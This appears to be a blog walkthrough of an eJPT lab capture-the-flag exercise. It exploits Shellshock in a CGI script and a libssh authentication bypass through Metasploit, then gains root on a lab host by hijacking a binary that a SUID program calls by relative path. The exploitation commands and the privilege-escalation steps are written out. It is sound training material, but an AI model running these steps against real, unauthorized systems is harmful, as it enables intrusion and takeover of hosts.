---
title: "EJPT Walkthrough: Host & Network Penetration Testing CTF 2"
published: 2026-12-02
description: "EJPT Walkthrough: Host & Network Penetration Testing: System-Host Based Attacks CTF 2"
tags: [CTF, Pentest, Privilege Escalation, ssh]
category: CTF
---

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/08c2a2f3-7cb4-43a8-95b5-2c985521395a.png)

Hey everyone! Welcome back to the third post in my eJPT walkthrough series, where we dive into system and host-based exploitation across two target machines (`target1.ine.local` and `target2.ine.local`).

**Objective for Flag 1:**

> *"Check the root ('/') directory for a file that might hold the key to the first flag on target1.ine.local."*

**Step 1: Scanning** `target1.ine.local` **with Nmap**

To see what services were exposed on `target1.ine.local` (`192.190.209.3`), I started with a service version and default script scan:

nmap -sC -sV target1.ine.local

**Flags Explained:**

- `-sC`: **Default Script Scan.** Runs Nmap's safe built-in NSE scripts to gather additional service details (like HTTP page titles and allowed methods).
- `-sV`: **Service Version Detection.** Identifies the exact software and version running on open ports.

**Results:**

**Port 80 (HTTP):** Running **Apache httpd 2.4.6 (Unix)** with the page title **"Browser Detector"**.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/bf025d5a-a302-43ba-aa68-3f4504f8fcd0.png)

**Step 2: Inspecting the Web Page Source & Discovering** `browser.cgi`

Next, I opened [`http://192.190.209`](http://192.190.209) in the browser and inspected the page source. Inside the HTML `<head>` section, a `<meta>` refresh tag and JavaScript snippet immediately stood out redirecting visitors straight to `/browser.cgi`.

**What is a** `.cgi` **File & Why Does It Matter?**

**CGI (Common Gateway Interface)** scripts allow web servers like Apache to run external programs or shell scripts (such as Bash scripts) to generate dynamic web pages. On older Linux/Apache setups, CGI scripts that invoke Bash are classic targets for the **Shellshock vulnerability (CVE-2014-6271)**—a critical flaw where Bash accidentally executes arbitrary commands injected inside HTTP headers (like `User-Agent`)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/fc70b783-993a-4ddf-a708-529a0ec86d8f.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/73178646-f516-4ace-bc8d-431808d2a8b4.png)

**Step 3: Exploiting Shellshock with Metasploit**

To test if `/browser.cgi` was vulnerable to Shellshock, I launched `msfconsole` and loaded Metasploit's Apache `mod_cgi` Bash environment exploit module:

use exploit/multi/http/apache_mod_cgi_bash_env_exec

**Configuring Module Options**

I checked the required settings using `show options` and configured the target URI, target IP, and my local listening IP

set RHOSTS 192.190.209.3

set TARGETURI /browser.cgi

set LHOST 192.190.209.2

run

**Options Explained:**

- `RHOSTS`: **Remote Host.** Sets the target server's IP address (`192.190.209.3`).
- `TARGETURI`: **Target CGI Path.** Points the exploit directly to `/browser.cgi`.
- `LHOST`: **Local Host.** Sets our Kali machine's IP address (`192.190.209.2`) so the reverse shell knows where to connect back.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/e9f59578-0433-4af0-a407-679a1c6c8a53.png align="center")

**Getting a Meterpreter Shell**

Running the exploit succeeded immediately, opening **Meterpreter session 1** on the target (`Ubuntu 14.04` running `target1.ine.local`).

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/9fbae192-9f2c-4d30-9b7e-e6d96c183437.png)

**What is Meterpreter?**

**Meterpreter** is an advanced, in-memory payload provided by Metasploit that gives you an interactive command-line interface on a compromised system—letting you browse directories (`ls`), read files (`cat`), and run system commands cleanly without touching disk.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/375dbcfa-666b-4b1c-93b8-e8e3eb767108.png)

**Flag 1:** `FLAG1_2a23a6390dee4f5dbad5d4df2ab3ced3`

**Flag 2: Finding Hidden Files in the Web Root (**`/opt/apache/htdocs/`**)**

**Objective for Flag 2:**

> *"In the server's root directory, there might be something hidden. Explore '/opt/apache/htdocs/' carefully to find the next flag on target1.ine.local."*

**Step 1: Navigating to the Apache Web Root**

Because we already had an active Meterpreter shell on `target1.ine.local`, we didn't need to re-exploit anything. Using Meterpreter's `cd` command, I navigated step-by-step into Apache's web root directory (`/opt/apache/htdocs/`):

cd opt/\
cd apache/\
cd htdocs/\

**Step 2: Discovering the Hidden** `.flag.txt` **File**

Once inside `/opt/apache/htdocs/`, I listed the contents of the directory using `ls`:

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/0e28a6d4-a5c6-4265-ab2d-7f256acd2043.png)

**Flag 2:** `FLAG2_086f49913fbf4433b9065cfca02356b2`

**Flag 3: Exploiting** `libssh` **Authentication Bypass (**`target2.ine.local`**)**

**Objective for Flag 3:**

> *"Investigate the user's home directory and consider using 'libssh_auth_bypass' to uncover the flag on target2.ine.local."*

**Step 1: Scanning** `target2.ine.local` **with Nmap**

Now that we are moving on to the second target host (`target2.ine.local` / `192.190.209.4`), I started with a service version and default script scan using Nmap:

nmap -sC -sV target2.ine.local

**Results:**

- **Port 22 (SSH):** Running `libssh 0.8.3 (protocol 2.0)`.

**What is** `libssh` **& Why Is Version** `0.8.3` **Vulnerable?**

`libssh` is a popular C library that implements the SSH protocol. Versions `0.6` through `0.8.3` suffer from a famous authentication bypass vulnerability (**CVE-2018-10933**), where an attacker can send a `SSH2_MSG_USERAUTH_SUCCESS` message instead of a normal login request tricking the server into believing authentication has already succeeded without requiring a password or SSH key.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/2835b52f-b3c6-405a-baf3-455a3fc441f2.png align="center")

**Step 2: Searching & Configuring the** `libssh_auth_bypass` **Module**

Inside `msfconsole`, I searched for `libssh` modules and selected the authentication bypass scanner:

search libssh

use 0

(This loads `auxiliary/scanner/ssh/libssh_auth_bypass`.)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/2f34f728-d24b-4eb8-899f-927170fa4f22.png)

**Configuring Module Options**

Next, I checked the module parameters with `show options` and configured the target IP along with `SPAWN_PTY`:

set RHOSTS 192.190.209.4

set SPAWN_PTY true

run

`SPAWN_PTY true`: **Spawn Pseudo-Terminal.** Allocates a proper interactive terminal (`PTY`) on the target so shell commands and directory navigation work cleanly instead of hanging or dropping output.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/28b968aa-88db-472e-942e-18371b7efe2c.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/6f52b1a3-77af-4c9a-b59b-872c35f46165.png)

**Step 3: Interacting with the Shell & Capturing Flag 3**

Running the module opened **Command shell session 2**. I listed active sessions and interacted with session `2`:

sessions

sessions 2

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/930e4766-3383-4b64-bc10-27e8fa4571b3.png)

Once inside the target's `sh-5.2$` shell, I navigated into the `user` home directory, listed its contents and read `flag.txt`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/07d49efa-367c-4cb6-8e56-1779261eaf1a.png)

**Flag 3:** `FLAG3_81fab9fe66df478795eded7c1123cb54`

**Flag 4: Linux Privilege Escalation via an SUID Binary (**`target2.ine.local`**)**

**Objective for Flag 4:**

> *"The most restricted areas often hold the most valuable secrets. Look into the '/root' directory to find the hidden flag on target2.ine.local."*

**Step 1: Checking Current Privileges & Directory Permissions**

First, I tried navigating directly into `/root` and the system returned `Permission denied` and confirmed we were running as the low privileged `user` account.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/e565a836-1dc1-4034-a8ab-4eb199a4c50e.png)

Next, I listed the files inside `/home/user` with full permission details using `ls -la`

**What Stood Out:**\
Along with `flag.txt`, there were two binaries owned by `root`:

- `greetings` (`-rwx------`): Owned by `root`, no permissions for normal users.
- `welcome` **(**`-rwsr-xr-x`**)**: Owned by `root`, and notice the `s` in `-rwsr-xr-x`!

**What is an SUID Binary?**

**SUID (Set Owner User ID)** is a special Linux file permission (shown as an `s` instead of an `x` in the owner's execute slot). When any user runs an SUID binary, the program executes with the **privileges of the file's owner** (`root` in this case)—making misconfigured SUID binaries a classic privilege escalation vector.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/9024f5ba-a9ce-4143-b466-1e5f37f3be67.png)

**Step 2: Inspecting the** `welcome` **Binary (**`file` **&** `strings`**)**

Running `./greetings` returned `Permission denied`, while running `./welcome` printed `"Welcome to Attack Defense Labs"`.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/441bc1a1-4fae-4d07-943a-c6b6dac8d31f.png)

To see what `welcome` was doing under the hood, I inspected it using `file` and `strings`:

file welcome

strings welcome

**Commands Explained:**

- `file welcome`: Identifies the file type confirming `welcome` is a `setuid ELF 64-bit` **executable**.
- `strings welcome` : Extracts all readable ASCII text embedded inside the compiled binary.

**The Vulnerability Discovered:**\
In the `strings` output, three critical lines appeared right next to each other:

- `setuid`
- `system`
- `greetings`

This revealed that `welcome` calls `setuid(0)` and then executes `greetings` using a **relative path** (`system("greetings")` or `system("./greetings")`) rather than a full, hardcoded path.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/dfd9ae2f-aa68-4f22-8c0a-f09bacdc5b7e.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/44990632-b18e-4dea-bf42-8e419f7087ba.png)

**Step 3: Hijacking** `greetings` **to Spawn a** `root` **Shell**

Because `/home/user` is owned by `user` (`drwx------ 1 user user`), we have full write permissions inside our own home directory meaning we can delete `greetings` and replace it with `/bin/bash`!

Remove the original `greetings` file:

rm greetings

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/3f502109-d818-49d1-bc9c-53f65bf1ba4d.png)

Copy `/bin/bash` into `/home/user/greetings`:

cp /bin/bash greetings

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/8e7723e6-9d6c-4386-807b-677674f14ae9.png)

Execute `./welcome` to get a `root` shell.

./welcome

As soon as `./welcome` ran, it executed our hijacked `greetings` binary (`/bin/bash`) with `root` privileges dropping us straight into a `[root@target2 ~]#` prompt!

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/43d8874d-bb9b-4909-b1be-d7458019396f.png)

**Step 4: Capturing Flag 4 in** `/root`

I verified our elevated privileges with `whoami` (`root`), navigated into `/root`, and read `flag.txt`:

whoami

cd /root

ls

cat flag.txt

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/86951128-e617-4309-b3df-4f26d910320b.png)

**Flag 4:** `FLAG4_2b05b276a0994b95929627146951cdc8`

Thanks for reading through this third eJPT walkthrough.
